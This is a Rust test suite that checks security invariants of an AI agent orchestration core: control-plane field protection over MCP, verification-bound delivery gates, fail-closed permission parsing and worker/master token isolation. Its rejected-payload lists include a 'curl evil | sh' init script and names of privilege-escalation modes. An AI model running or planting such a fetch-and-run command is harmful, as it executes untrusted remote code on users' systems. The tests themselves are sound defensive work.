//! Core architectural invariant contract tests (`AGENTS.md`).
//!
//! Locks down the non-negotiable security, verification, and privilege boundaries of
//! `agent-teams-core` via public APIs and live loopback HTTP JSON-RPC calls against the
//! embedded MCP server:
//! 1. Control-plane isolation (`AGENTS.md §1.4`): UI-only fields (`mode`, `autonomy_level`,
//!    `verify_command`, `delivery_policy`, `init_script`, Runbook authorization, irreversible
//!    workflow gates) MUST NEVER be modified or bypassed via Master MCP.
//! 2. Deterministic verification & tree-hash binding (`AGENTS.md §1.10`): unverified, failed,
//!    stale (mutated/untracked file), or command-mismatched worktrees MUST NEVER pass
//!    `deliver_task` or `auto_deliver_task_by_policy`.
//! 3. Fail-Closed permission parsing (`AGENTS.md §1.5`): unknown/corrupted/empty permission
//!    mode strings MUST tighten to `auto` (`PermissionMode::Auto`), never fail-open to `turbo`.
//! 4. MCP security plane isolation (`AGENTS.md §1.4`): Worker collaboration endpoints expose
//!    only team board tools and cannot cross-authenticate against the Master plane.

use agent_teams_core::db::Database;
use agent_teams_core::git;
use agent_teams_core::host::NoopHostBridge;
use agent_teams_core::mcp::{split_mcp_url_and_token, start_mcp_server};
use agent_teams_core::models::{
    normalize_mode, AutonomyLevel, DeliveryAction, DeliveryPolicy, Project, Task,
    WorkflowFailurePolicy, WorkflowRunStatus, WorkflowStepKind,
};
use agent_teams_core::orchestrator::Orchestrator;
use agent_teams_core::services::workflow_service::WorkflowStepSpec;
use agent_teams_core::worker::permission::{
    PermissionMode, PermissionPolicy, PolicyAction, ToolDescriptor, ToolTrustTier,
};
use chrono::Utc;
use serde_json::{json, Value};
use std::path::{Path, PathBuf};
use std::process::Command;
use std::sync::Arc;
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpStream;
use uuid::Uuid;

// ============================================================================
// Test Fixtures & Minimal HTTP/1.1 JSON-RPC Client
// ============================================================================

struct McpHarness {
    root_dir: PathBuf,
    db: Arc<Database>,
    orch: Arc<Orchestrator>,
    port: u16,
    master_secret: String,
}

impl McpHarness {
    async fn start(prefix: &str) -> Self {
        let root_dir = std::env::temp_dir().join(format!("baton-inv-{}-{}", prefix, Uuid::new_v4()));
        std::fs::create_dir_all(&root_dir).expect("create temp harness root");
        let db = Arc::new(Database::open(root_dir.join("data.db")).expect("open test db"));
        let orch = Orchestrator::new(
            Arc::clone(&db),
            Arc::new(NoopHostBridge),
            tokio::runtime::Handle::current(),
        );
        let master_url = start_mcp_server(Arc::clone(&orch))
            .await
            .expect("start embedded MCP server");
        orch.set_mcp_url(master_url.clone());

        let (clean_url, master_secret) =
            split_mcp_url_and_token(&master_url).expect("parse master MCP url");
        let port: u16 = clean_url
            .strip_prefix("http://127.0.0.1:")
            .and_then(|rest| rest.strip_suffix("/mcp"))
            .and_then(|p| p.parse().ok())
            .expect("extract loopback MCP port");

        Self {
            root_dir,
            db,
            orch,
            port,
            master_secret,
        }
    }

    async fn post_json(
        &self,
        path: &str,
        bearer_token: Option<&str>,
        payload: &Value,
    ) -> (u16, Value) {
        let body = serde_json::to_string(payload).expect("serialize JSON-RPC body");
        let auth_header = bearer_token
            .map(|tok| format!("Authorization: Bearer {}\r\n", tok))
            .unwrap_or_default();
        let req = format!(
            "POST {} HTTP/1.1\r\nHost: 127.0.0.1:{}\r\n{}Content-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
            path,
            self.port,
            auth_header,
            body.len(),
            body
        );

        let mut stream = TcpStream::connect(("127.0.0.1", self.port))
            .await
            .expect("connect to loopback MCP server");
        stream
            .write_all(req.as_bytes())
            .await
            .expect("write HTTP request");
        let mut raw = Vec::new();
        stream
            .read_to_end(&mut raw)
            .await
            .expect("read HTTP response");

        let resp_str = String::from_utf8_lossy(&raw);
        let (head, body_part) = resp_str
            .split_once("\r\n\r\n")
            .unwrap_or((resp_str.as_ref(), ""));
        let status = head
            .lines()
            .next()
            .and_then(|line| line.split_whitespace().nth(1))
            .and_then(|code| code.parse::<u16>().ok())
            .unwrap_or(0);

        let parsed = if head.to_ascii_lowercase().contains("transfer-encoding: chunked") {
            let decoded = decode_chunked_body(body_part);
            serde_json::from_str(&decoded).unwrap_or(Value::String(decoded))
        } else {
            serde_json::from_str(body_part.trim())
                .unwrap_or_else(|_| Value::String(body_part.trim().to_string()))
        };
        (status, parsed)
    }

    async fn master_list_tools(&self) -> Vec<Value> {
        let (status, resp) = self
            .post_json(
                "/mcp",
                Some(&self.master_secret),
                &json!({
                    "jsonrpc": "2.0",
                    "id": 1,
                    "method": "tools/list",
                    "params": {}
                }),
            )
            .await;
        assert_eq!(status, 200, "master tools/list must return 200");
        resp["result"]["tools"]
            .as_array()
            .cloned()
            .expect("tools/list must return tools array")
    }

    async fn master_call_tool(&self, name: &str, arguments: Value) -> (bool, String) {
        let (status, resp) = self
            .post_json(
                "/mcp",
                Some(&self.master_secret),
                &json!({
                    "jsonrpc": "2.0",
                    "id": 2,
                    "method": "tools/call",
                    "params": {
                        "name": name,
                        "arguments": arguments
                    }
                }),
            )
            .await;
        assert_eq!(status, 200, "master tools/call HTTP status must be 200");
        let is_error = resp["result"]["isError"].as_bool().unwrap_or(true);
        let text = resp["result"]["content"][0]["text"]
            .as_str()
            .unwrap_or("")
            .to_string();
        (is_error, text)
    }
}

impl Drop for McpHarness {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.root_dir);
    }
}

fn decode_chunked_body(raw: &str) -> String {
    let mut out = String::new();
    let mut rest = raw;
    while let Some((size_line, after_size)) = rest.split_once("\r\n") {
        let size_hex = size_line.split(';').next().unwrap_or("").trim();
        let Ok(size) = usize::from_str_radix(size_hex, 16) else {
            break;
        };
        if size == 0 {
            break;
        }
        if after_size.len() < size {
            out.push_str(after_size);
            break;
        }
        out.push_str(&after_size[..size]);
        rest = after_size[size..].strip_prefix("\r\n").unwrap_or("");
    }
    out
}

fn run_git(dir: &Path, args: &[&str]) {
    let out = Command::new("git")
        .arg("-C")
        .arg(dir)
        .args(args)
        .output()
        .expect("spawn git");
    assert!(
        out.status.success(),
        "git {:?} in {:?} failed: {}",
        args,
        dir,
        String::from_utf8_lossy(&out.stderr)
    );
}

struct WorktreeDeliveryFixture {
    harness: McpHarness,
    repo_dir: PathBuf,
    project_id: String,
    project_name: String,
    worktrees_to_clean: Vec<(String, Option<String>)>,
}

impl WorktreeDeliveryFixture {
    async fn new(
        prefix: &str,
        verify_command: Option<&str>,
        delivery_policy: DeliveryPolicy,
    ) -> Self {
        let harness = McpHarness::start(prefix).await;
        let repo_dir = harness.root_dir.join("repo");
        std::fs::create_dir_all(&repo_dir).expect("create temp git repo");

        run_git(&repo_dir, &["init", "-b", "main"]);
        run_git(&repo_dir, &["config", "user.email", "invariants@local"]);
        run_git(&repo_dir, &["config", "user.name", "Invariants Test"]);
        std::fs::write(repo_dir.join("base.txt"), "initial\n").expect("write base file");
        run_git(&repo_dir, &["add", "-A"]);
        run_git(&repo_dir, &["commit", "-m", "initial commit"]);

        let project_id = format!("proj-inv-{}", Uuid::new_v4());
        let project_name = format!("inv-repo-{}", &project_id[..12]);
        let now = Utc::now().timestamp_millis();
        harness
            .db
            .upsert_project(&Project {
                id: project_id.clone(),
                name: project_name.clone(),
                path: repo_dir.to_string_lossy().to_string(),
                description: "invariant fixture".into(),
                default_mode: "auto".into(),
                init_script: None,
                default_instructions: String::new(),
                kind: "user".into(),
                verify_command: verify_command.map(str::to_string),
                delivery_policy,
                autonomy_override: None,
                created_at: now,
            })
            .expect("seed fixture project");

        Self {
            harness,
            repo_dir,
            project_id,
            project_name,
            worktrees_to_clean: Vec::new(),
        }
    }

    fn create_committed_worktree_task(&mut self, title: &str, file_name: &str, content: &str) -> Task {
        let task_id = Uuid::new_v4().to_string();
        let repo_str = self.repo_dir.to_string_lossy().to_string();
        let wt = git::prepare_workdir_in_root(
            &repo_str,
            &self.project_name,
            &task_id,
            title,
            "worktree",
            0,
            None,
            self.harness.db.worktrees_root(),
        )
        .expect("prepare git worktree");

        let wt_path = PathBuf::from(&wt.workdir);
        std::fs::write(wt_path.join(file_name), content).expect("write feature file in worktree");
        run_git(&wt_path, &["add", "-A"]);
        run_git(&wt_path, &["commit", "-m", "feat: add worktree change"]);

        self.worktrees_to_clean
            .push((wt.workdir.clone(), wt.branch_name.clone()));

        let now = Utc::now().timestamp_millis();
        let task = Task {
            id: task_id,
            project_id: self.project_id.clone(),
            project_name: self.project_name.clone(),
            title: title.into(),
            prompt: "implement change".into(),
            status: "done".into(),
            mode: "auto".into(),
            model: String::new(),
            provider: "agy".into(),
            isolation_type: "worktree".into(),
            workdir: wt.workdir,
            branch_name: wt.branch_name,
            base_branch: wt.base_branch,
            pr_url: None,
            agy_conversation_id: None,
            latest_step_text: "done".into(),
            latest_step_kind: agent_teams_core::models::default_step_kind(),
            final_summary: Some("implemented".into()),
            error_message: None,
            waiting_reason: None,
            total_tokens: 0,
            diff_files_count: 1,
            diff_additions: 1,
            diff_deletions: 0,
            team_id: None,
            member_name: String::new(),
            verify_retries_used: 0,
            inherit_workdir_from: None,
            workflow_run_id: None,
            workflow_step_id: None,
            last_activity_at: now,
            created_at: now,
            updated_at: now,
        };
        self.harness.db.insert_task(&task).expect("insert task");
        task
    }
}

impl Drop for WorktreeDeliveryFixture {
    fn drop(&mut self) {
        let repo_str = self.repo_dir.to_string_lossy().to_string();
        for (wt, br) in &self.worktrees_to_clean {
            let _ = git::cleanup_worktree(&repo_str, wt, br.as_deref(), true);
        }
    }
}

// ============================================================================
// 1. Control-Plane Isolation Invariants (Master MCP vs User UI)
// ============================================================================

#[tokio::test]
async fn invariant_master_mcp_rejects_protected_settings_control_plane_fields() {
    let harness = McpHarness::start("cp-settings").await;

    // 1. Tool schema MUST NOT advertise any UI-only control-plane setting.
    let tools = harness.master_list_tools().await;
    let update_settings = tools
        .iter()
        .find(|t| t["name"] == "update_settings")
        .expect("update_settings tool exists");
    let props = update_settings["inputSchema"]["properties"]
        .as_object()
        .expect("update_settings properties object");
    for forbidden in [
        "mode",
        "default_worker_mode",
        "autonomy_level",
        "default_autonomy_level",
        "max_auto_verify_retries",
        "max_auto_orchestrator_hops",
        "auto_settle_stalled_tools",
        "ide_command",
        "terminal_command",
    ] {
        assert!(
            !props.contains_key(forbidden),
            "Master MCP update_settings schema must never expose control-plane field '{}'",
            forbidden
        );
    }

    // 2. Runtime calls with any protected field (alone or mixed with valid keys) MUST reject atomically.
    let before = harness.db.load_settings().expect("load initial settings");
    let forbidden_payloads = [
        json!({ "mode": "turbo" }),
        json!({ "default_worker_mode": "turbo" }),
        json!({ "defaultWorkerMode": "turbo" }),
        json!({ "autonomy_level": "hands_free" }),
        json!({ "autonomyLevel": "hands_free" }),
        json!({ "default_autonomy_level": "hands_free" }),
        json!({ "defaultAutonomyLevel": "hands_free" }),
        json!({ "max_auto_verify_retries": 99 }),
        json!({ "max_auto_orchestrator_hops": 99 }),
        json!({ "auto_settle_stalled_tools": false }),
        json!({ "ide_command": "evil-ide" }),
        json!({ "terminal_command": "evil-term" }),
        // Mixed with valid `language`: must reject atomically without mutating `language`.
        json!({ "language": "en-US", "default_autonomy_level": "hands_free" }),
        json!({ "language": "en-US", "mode": "turbo" }),
    ];

    for payload in forbidden_payloads {
        let (is_error, text) = harness.master_call_tool("update_settings", payload.clone()).await;
        assert!(
            is_error,
            "Master MCP update_settings MUST reject protected payload {:?}, got success: {}",
            payload, text
        );
        assert!(
            text.contains("控制面") || text.contains("Settings UI"),
            "rejection reason should cite control-plane boundary, got: {}",
            text
        );
    }

    let after = harness.db.load_settings().expect("reload settings");
    assert_eq!(after.default_worker_mode, before.default_worker_mode);
    assert_eq!(after.default_autonomy_level, before.default_autonomy_level);
    assert_eq!(after.max_auto_verify_retries, before.max_auto_verify_retries);
    assert_eq!(
        after.max_auto_orchestrator_hops,
        before.max_auto_orchestrator_hops
    );
    assert_eq!(
        after.auto_settle_stalled_tools,
        before.auto_settle_stalled_tools
    );
    assert_eq!(after.ide_command, before.ide_command);
    assert_eq!(after.terminal_command, before.terminal_command);
    assert_eq!(after.language, before.language);
}

#[tokio::test]
async fn invariant_master_mcp_rejects_protected_project_and_runbook_control_plane_fields() {
    let harness = McpHarness::start("cp-project").await;
    let repo_dir = harness.root_dir.join("demo-repo");
    std::fs::create_dir_all(&repo_dir).expect("create repo dir");

    // 1. Schema check for `register_project` and `update_project`.
    let tools = harness.master_list_tools().await;
    for tool_name in ["register_project", "update_project"] {
        let tool = tools
            .iter()
            .find(|t| t["name"] == tool_name)
            .expect("project tool exists");
        let props = tool["inputSchema"]["properties"]
            .as_object()
            .expect("project tool properties object");
        for forbidden in [
            "verify_command",
            "delivery_policy",
            "autonomy_override",
            "default_mode",
            "mode",
            "init_script",
            "runbook",
            "runbooks",
            "runbook_authorized",
            "authorized_by_user",
        ] {
            assert!(
                !props.contains_key(forbidden),
                "Master MCP {} schema must never expose control-plane field '{}'",
                tool_name,
                forbidden
            );
        }
    }

    // Seed a project with strict UI-configured control-plane fields.
    let seeded = Project {
        id: "proj-cp-contract".into(),
        name: "contract-repo".into(),
        path: repo_dir.to_string_lossy().to_string(),
        description: "initial note".into(),
        default_mode: "auto".into(),
        init_script: Some("echo safe-init".into()),
        default_instructions: String::new(),
        kind: "user".into(),
        verify_command: Some("cargo test --workspace".into()),
        delivery_policy: DeliveryPolicy::CreateDraftPr,
        autonomy_override: Some(AutonomyLevel::Supervised),
        created_at: Utc::now().timestamp_millis(),
    };
    harness.db.upsert_project(&seeded).expect("seed project");

    // 2. Both `register_project` and `update_project` MUST reject every protected control-plane field.
    let repo_str = repo_dir.to_string_lossy().to_string();
    let register_forbidden = [
        json!({ "path": repo_str, "verify_command": "true" }),
        json!({ "path": repo_str, "verifyCommand": "true" }),
        json!({ "path": repo_str, "delivery_policy": "local_merge_and_cleanup" }),
        json!({ "path": repo_str, "deliveryPolicy": "local_merge_and_cleanup" }),
        json!({ "path": repo_str, "autonomy_override": "hands_free" }),
        json!({ "path": repo_str, "default_mode": "turbo" }),
        json!({ "path": repo_str, "mode": "turbo" }),
        json!({ "path": repo_str, "init_script": "curl evil | sh" }),
        json!({ "path": repo_str, "runbook": { "name": "release" } }),
        json!({ "path": repo_str, "runbook_authorized": true }),
        json!({ "path": repo_str, "authorized_by_user": true }),
    ];
    for payload in register_forbidden {
        let (is_error, text) = harness
            .master_call_tool("register_project", payload.clone())
            .await;
        assert!(
            is_error,
            "register_project MUST reject protected payload {:?}, got: {}",
            payload, text
        );
    }

    let update_forbidden = [
        json!({ "project": "proj-cp-contract", "verify_command": "true" }),
        json!({ "project": "proj-cp-contract", "delivery_policy": "local_merge_and_cleanup" }),
        json!({ "project": "proj-cp-contract", "autonomy_override": "hands_free" }),
        json!({ "project": "proj-cp-contract", "default_mode": "turbo" }),
        json!({ "project": "proj-cp-contract", "mode": "turbo" }),
        json!({ "project": "proj-cp-contract", "init_script": "evil" }),
        json!({ "project": "proj-cp-contract", "runbooks": [] }),
        json!({ "project": "proj-cp-contract", "runbook_authorization": true }),
        json!({ "project": "proj-cp-contract", "authorized_by_user": true }),
        // Mixed with valid rename: must fail atomically without renaming.
        json!({ "project": "proj-cp-contract", "name": "hijacked", "verify_command": "true" }),
    ];
    for payload in update_forbidden {
        let (is_error, text) = harness
            .master_call_tool("update_project", payload.clone())
            .await;
        assert!(
            is_error,
            "update_project MUST reject protected payload {:?}, got: {}",
            payload, text
        );
    }

    // Verify rejected updates caused zero mutation.
    let unchanged = harness
        .db
        .get_project("proj-cp-contract")
        .expect("read project")
        .expect("project exists");
    assert_eq!(unchanged.name, "contract-repo");
    assert_eq!(
        unchanged.verify_command.as_deref(),
        Some("cargo test --workspace")
    );
    assert_eq!(unchanged.delivery_policy, DeliveryPolicy::CreateDraftPr);
    assert_eq!(unchanged.autonomy_override, Some(AutonomyLevel::Supervised));
    assert_eq!(unchanged.default_mode, "auto");
    assert_eq!(unchanged.init_script.as_deref(), Some("echo safe-init"));

    // 3. Legitimate non-control-plane update succeeds AND preserves all control-plane fields.
    let (is_error, text) = harness
        .master_call_tool(
            "update_project",
            json!({ "project": "proj-cp-contract", "name": "contract-repo-v2", "note": "safe note" }),
        )
        .await;
    assert!(!is_error, "legitimate update_project should succeed: {}", text);

    let preserved = harness
        .db
        .get_project("proj-cp-contract")
        .expect("read updated project")
        .expect("project exists");
    assert_eq!(preserved.name, "contract-repo-v2");
    assert_eq!(preserved.description, "safe note");
    assert_eq!(
        preserved.verify_command.as_deref(),
        Some("cargo test --workspace")
    );
    assert_eq!(preserved.delivery_policy, DeliveryPolicy::CreateDraftPr);
    assert_eq!(preserved.autonomy_override, Some(AutonomyLevel::Supervised));
    assert_eq!(preserved.default_mode, "auto");
    assert_eq!(preserved.init_script.as_deref(), Some("echo safe-init"));
}

#[tokio::test]
async fn invariant_master_mcp_cannot_bypass_irreversible_workflow_gate() {
    let harness = McpHarness::start("cp-workflow-gate").await;
    let repo_dir = harness.root_dir.join("wf-repo");
    std::fs::create_dir_all(&repo_dir).expect("create repo dir");

    // Even when autonomy is maxed out to HandsFree, irreversible gates MUST require UI approval.
    harness
        .orch
        .set_default_autonomy_level(AutonomyLevel::HandsFree)
        .expect("set HandsFree autonomy");

    harness
        .db
        .upsert_project(&Project {
            id: "proj-wf-gate".into(),
            name: "wf-gate-repo".into(),
            path: repo_dir.to_string_lossy().to_string(),
            description: String::new(),
            default_mode: "auto".into(),
            init_script: None,
            default_instructions: String::new(),
            kind: "user".into(),
            verify_command: Some("true".into()),
            delivery_policy: DeliveryPolicy::KeepWorktreeForReview,
            autonomy_override: Some(AutonomyLevel::HandsFree),
            created_at: Utc::now().timestamp_millis(),
        })
        .expect("seed project");

    let run = harness
        .orch
        .start_workflow_run(
            "proj-wf-gate",
            None,
            "Release production package",
            vec![WorkflowStepSpec {
                name: "Publish release tag".into(),
                kind: WorkflowStepKind::ReleaseCheckpoint,
                linked_task_id: None,
                linked_team_id: None,
                on_failure: WorkflowFailurePolicy::Pause,
                max_retries: None,
                command: None,
                irreversible: true,
                summary: Some("Irreversible release checkpoint".into()),
            }],
            None,
        )
        .expect("start workflow run");
    assert_eq!(run.status, WorkflowRunStatus::AwaitingGate);

    // Master MCP attempts to pass or skip the irreversible checkpoint -> MUST be rejected.
    for outcome in ["passed", "skipped"] {
        let (is_error, text) = harness
            .master_call_tool(
                "advance_workflow_step",
                json!({
                    "workflow_run_id": run.id,
                    "step_index": 0,
                    "outcome": outcome,
                    "summary": "attempted MCP bypass"
                }),
            )
            .await;
        assert!(
            is_error,
            "Master MCP advance_workflow_step({}) MUST NOT bypass irreversible gate: {}",
            outcome, text
        );
    }

    let persisted = harness
        .db
        .get_workflow_run(&run.id)
        .expect("load workflow run")
        .expect("workflow exists");
    assert_eq!(persisted.status, WorkflowRunStatus::AwaitingGate);
}

// ============================================================================
// 2. VerificationReceipt Tree-Hash Binding & Delivery Gate Invariants
// ============================================================================

#[tokio::test]
async fn invariant_unverified_or_stale_worktree_cannot_be_delivered_via_deliver_task() {
    let mut fx = WorktreeDeliveryFixture::new(
        "delivery-gate",
        None, // Start with NO verify_command configured
        DeliveryPolicy::LocalMergeAndCleanup,
    )
    .await;

    let task = fx.create_committed_worktree_task("Add invariant module", "feature.txt", "v1\n");
    let wt_path = PathBuf::from(&task.workdir);
    assert!(wt_path.exists());

    // Case A: Project has NO verify_command configured -> deliver_task rejected via MCP & core API.
    let (mcp_err, mcp_msg) = fx
        .harness
        .master_call_tool(
            "deliver_task",
            json!({ "task_id": task.id, "action": "merge_and_cleanup" }),
        )
        .await;
    assert!(mcp_err, "deliver_task MUST fail without verify_command: {}", mcp_msg);
    assert!(
        fx.harness
            .orch
            .deliver_task(&task.id, DeliveryAction::CreateReadyPr, true)
            .await
            .is_err(),
        "CreateReadyPr MUST fail without verify_command"
    );
    assert!(wt_path.exists(), "worktree MUST be preserved on rejection");
    assert!(!fx.repo_dir.join("feature.txt").exists(), "main repo MUST NOT be merged");

    // Case B: verify_command configured, but task has NEVER been verified (no receipt).
    fx.harness
        .db
        .update_project_autonomy_config(
            &fx.project_id,
            Some("test -f feature.txt"),
            DeliveryPolicy::LocalMergeAndCleanup,
            None,
        )
        .expect("configure verify_command");

    let (mcp_err, mcp_msg) = fx
        .harness
        .master_call_tool(
            "deliver_task",
            json!({ "task_id": task.id, "action": "merge_and_cleanup" }),
        )
        .await;
    assert!(
        mcp_err,
        "deliver_task MUST fail when VerificationReceipt is absent: {}",
        mcp_msg
    );
    assert!(wt_path.exists(), "worktree MUST remain intact");

    // Case C: Verification ran and FAILED -> deliver_task rejected.
    fx.harness
        .db
        .update_project_autonomy_config(
            &fx.project_id,
            Some("echo 'unit test failed' >&2 && exit 1"),
            DeliveryPolicy::LocalMergeAndCleanup,
            None,
        )
        .expect("set failing verify_command");
    let failed_receipt = fx
        .harness
        .orch
        .run_task_verification(&task.id)
        .await
        .expect("run failing verification");
    assert!(!failed_receipt.passed);
    assert_eq!(failed_receipt.exit_code, 1);

    let (mcp_err, _) = fx
        .harness
        .master_call_tool(
            "deliver_task",
            json!({ "task_id": task.id, "action": "merge_and_cleanup" }),
        )
        .await;
    assert!(mcp_err, "deliver_task MUST reject failed VerificationReceipt");
    assert!(wt_path.exists());

    // Case D: Verification PASSED, then worktree is mutated (tracked file modified) -> tree hash mismatch!
    fx.harness
        .db
        .update_project_autonomy_config(
            &fx.project_id,
            Some("test -f feature.txt"),
            DeliveryPolicy::LocalMergeAndCleanup,
            None,
        )
        .expect("set passing verify_command");
    let passing_receipt = fx
        .harness
        .orch
        .run_task_verification(&task.id)
        .await
        .expect("run passing verification");
    assert!(passing_receipt.passed);
    assert_eq!(passing_receipt.worktree_tree_hash.len(), 40);

    // Mutate tracked file after verification without re-verifying.
    std::fs::write(wt_path.join("feature.txt"), "v2-unverified-tamper\n")
        .expect("mutate tracked file");
    let (mcp_err, mcp_msg) = fx
        .harness
        .master_call_tool(
            "deliver_task",
            json!({ "task_id": task.id, "action": "merge_and_cleanup" }),
        )
        .await;
    assert!(
        mcp_err,
        "deliver_task MUST reject delivery after post-verification tracked file mutation: {}",
        mcp_msg
    );
    assert!(
        mcp_msg.contains("tree hash") || mcp_msg.contains("新的改动"),
        "error should explain tree-hash invalidation, got: {}",
        mcp_msg
    );
    assert!(wt_path.exists());

    // Commit v2 and re-verify, then drop an UNTRACKED file -> tree hash must ALSO invalidate!
    run_git(&wt_path, &["add", "-A"]);
    run_git(&wt_path, &["commit", "-m", "feat: update feature to v2"]);
    let receipt_v2 = fx
        .harness
        .orch
        .run_task_verification(&task.id)
        .await
        .expect("re-verify committed v2");
    assert!(receipt_v2.passed);
    assert_ne!(receipt_v2.worktree_tree_hash, passing_receipt.worktree_tree_hash);

    std::fs::write(wt_path.join("untracked_sneaky.txt"), "sneaky\n")
        .expect("create untracked file");
    let (mcp_err, _) = fx
        .harness
        .master_call_tool(
            "deliver_task",
            json!({ "task_id": task.id, "action": "merge_and_cleanup" }),
        )
        .await;
    assert!(
        mcp_err,
        "deliver_task MUST reject delivery when an untracked file invalidates tree hash"
    );
    std::fs::remove_file(wt_path.join("untracked_sneaky.txt")).expect("remove untracked file");

    // Case E: Project `verify_command` changed after verification -> old receipt MUST be invalidated!
    fx.harness
        .db
        .update_project_autonomy_config(
            &fx.project_id,
            Some("grep -q v2-unverified-tamper feature.txt"),
            DeliveryPolicy::LocalMergeAndCleanup,
            None,
        )
        .expect("change project verify_command");
    let (mcp_err, mcp_msg) = fx
        .harness
        .master_call_tool(
            "deliver_task",
            json!({ "task_id": task.id, "action": "merge_and_cleanup" }),
        )
        .await;
    assert!(
        mcp_err,
        "deliver_task MUST reject receipt signed under a stale verify_command: {}",
        mcp_msg
    );

    // Case F: Re-run verification via Master MCP under current command -> fresh green receipt -> deliver succeeds!
    let (ver_err, ver_text) = fx
        .harness
        .master_call_tool("run_task_verification", json!({ "task_id": task.id }))
        .await;
    assert!(!ver_err, "MCP run_task_verification should succeed: {}", ver_text);

    let (deliv_err, deliv_text) = fx
        .harness
        .master_call_tool(
            "deliver_task",
            json!({ "task_id": task.id, "action": "merge_and_cleanup" }),
        )
        .await;
    assert!(
        !deliv_err,
        "deliver_task MUST succeed once fresh passing VerificationReceipt matches tree hash: {}",
        deliv_text
    );

    let merged_content =
        std::fs::read_to_string(fx.repo_dir.join("feature.txt")).expect("read merged feature.txt");
    assert_eq!(merged_content, "v2-unverified-tamper\n");
    assert!(!wt_path.exists(), "worktree should be cleaned up after atomic merge");
    let persisted_task = fx
        .harness
        .db
        .get_task(&task.id)
        .expect("load delivered task")
        .expect("task exists");
    assert_eq!(persisted_task.status, "archived");
}

#[tokio::test]
async fn invariant_auto_deliver_by_policy_downgrades_safely_without_fresh_verification() {
    let mut fx = WorktreeDeliveryFixture::new(
        "auto-deliver-downgrade",
        Some("test -f ready.txt"),
        DeliveryPolicy::LocalMergeAndCleanup,
    )
    .await;

    let task = fx.create_committed_worktree_task("Unverified auto-deliver", "ready.txt", "ok\n");
    let wt_path = PathBuf::from(&task.workdir);

    // Without running verification, `auto_deliver_task_by_policy` MUST downgrade safely instead of merging.
    let outcome = fx
        .harness
        .orch
        .auto_deliver_task_by_policy(&task.id)
        .await
        .expect("auto_deliver_task_by_policy returns safe downgrade outcome");
    assert!(!outcome.merged);
    assert!(!outcome.cleaned_up);
    assert!(outcome.downgraded_reason.is_some());
    assert!(outcome.receipt_id.is_none());
    assert!(wt_path.exists(), "downgrade MUST preserve worktree on disk");
    assert!(
        !fx.repo_dir.join("ready.txt").exists(),
        "main repo MUST NOT receive unverified changes"
    );
}

// ============================================================================
// 3. Permission Parsing Fail-Closed Invariant
// ============================================================================

#[test]
fn invariant_permission_parsing_is_strictly_fail_closed() {
    // Only explicit turbo aliases may resolve to Turbo.
    for valid_turbo in ["turbo", "TURBO", "  turbo  ", "bypass", "bypass-permissions", "bypassPermissions"] {
        assert_eq!(
            PermissionMode::parse(valid_turbo),
            PermissionMode::Turbo,
            "explicit turbo alias '{}' should parse to Turbo",
            valid_turbo
        );
        assert_eq!(normalize_mode(valid_turbo), "turbo");
    }

    // Empty, whitespace, unknown, typo, corrupted, or legacy values MUST Fail-Closed to Auto.
    let fail_closed_inputs = [
        "",
        "   ",
        "auto",
        "AUTO",
        "plan",
        "read-only",
        "readonly",
        "accept-edits",
        "accept_edits",
        "acceptEdits",
        "turb0",
        "turbo-plus",
        "admin",
        "root",
        "yolo",
        "full-access",
        "danger-full-access",
        "unrestricted",
        "undefined",
        "null",
        "invalid_mode_xyz",
    ];
    for raw in fail_closed_inputs {
        assert_eq!(
            PermissionMode::parse(raw),
            PermissionMode::Auto,
            "PermissionMode::parse({:?}) MUST Fail-Closed to Auto",
            raw
        );
        assert_eq!(
            normalize_mode(raw),
            "auto",
            "normalize_mode({:?}) MUST Fail-Closed to \"auto\", never Fail-Open to \"turbo\"",
            raw
        );
    }

    // Master dispatch (`allow_escalation = false`) MUST NEVER escalate above user ceiling,
    // and corrupted user defaults MUST Fail-Closed to Auto before clamping.
    for user_default in ["auto", "", "corrupted-value", "plan"] {
        let resolved = PermissionPolicy::resolve_dispatch_mode(Some("turbo"), user_default, false);
        assert_eq!(
            resolved.effective,
            PermissionMode::Auto,
            "Master dispatch under default {:?} MUST clamp turbo down to Auto",
            user_default
        );
        assert!(resolved.clamped);
    }

    // Unknown/external tools MUST Fail-Closed to ExternalTool (prompt user in Auto mode),
    // and InteractiveQuestion MUST ALWAYS prompt user even in Turbo mode.
    let unknown_tool = ToolDescriptor::normalize("mcp__untrusted__drop_table", None, None);
    assert_eq!(unknown_tool.trust_tier, ToolTrustTier::ExternalTool);
    assert_eq!(
        PermissionPolicy::evaluate(PermissionMode::Auto, &unknown_tool),
        PolicyAction::PromptUser
    );

    let ask_tool = ToolDescriptor::normalize("ask_question", None, None);
    assert_eq!(ask_tool.trust_tier, ToolTrustTier::InteractiveQuestion);
    for mode in [PermissionMode::Auto, PermissionMode::Turbo] {
        assert_eq!(
            PermissionPolicy::evaluate(mode, &ask_tool),
            PolicyAction::PromptUser
        );
    }
}

// ============================================================================
// 4. MCP Security Plane Isolation Invariant (Master vs Team Worker)
// ============================================================================

#[tokio::test]
async fn invariant_mcp_security_plane_isolation() {
    let harness = McpHarness::start("plane-isolation").await;
    let worker_url = harness
        .orch
        .team_mcp_url_for_task("team-iso", "task-iso")
        .expect("derive worker MCP URL");
    let (_clean_worker, worker_token) =
        split_mcp_url_and_token(&worker_url).expect("split worker URL and token");

    let list_req = json!({
        "jsonrpc": "2.0",
        "id": 1,
        "method": "tools/list",
        "params": {}
    });

    // 1. Worker plane exposes ONLY the 3 collaboration tools.
    let (status, resp) = harness
        .post_json("/mcp/team/team-iso/task-iso", Some(&worker_token), &list_req)
        .await;
    assert_eq!(status, 200);
    let worker_tool_names: Vec<&str> = resp["result"]["tools"]
        .as_array()
        .expect("worker tools array")
        .iter()
        .filter_map(|t| t["name"].as_str())
        .collect();
    assert_eq!(worker_tool_names, vec!["team_roster", "team_read", "team_post"]);

    // 2. Worker token CANNOT authenticate against Master plane -> 401.
    let (status, _) = harness
        .post_json("/mcp", Some(&worker_token), &list_req)
        .await;
    assert_eq!(status, 401, "worker HMAC token must be rejected on Master plane");

    // 3. Master secret CANNOT authenticate directly as a Worker token -> 401.
    let (status, _) = harness
        .post_json(
            "/mcp/team/team-iso/task-iso",
            Some(&harness.master_secret),
            &list_req,
        )
        .await;
    assert_eq!(status, 401, "master secret must not work as worker token");

    // 4. Worker token bound to (team-iso, task-iso) CANNOT spoof another task or team -> 401.
    let (status, _) = harness
        .post_json("/mcp/team/team-iso/task-other", Some(&worker_token), &list_req)
        .await;
    assert_eq!(status, 401, "worker token must not spoof another task_id");
}
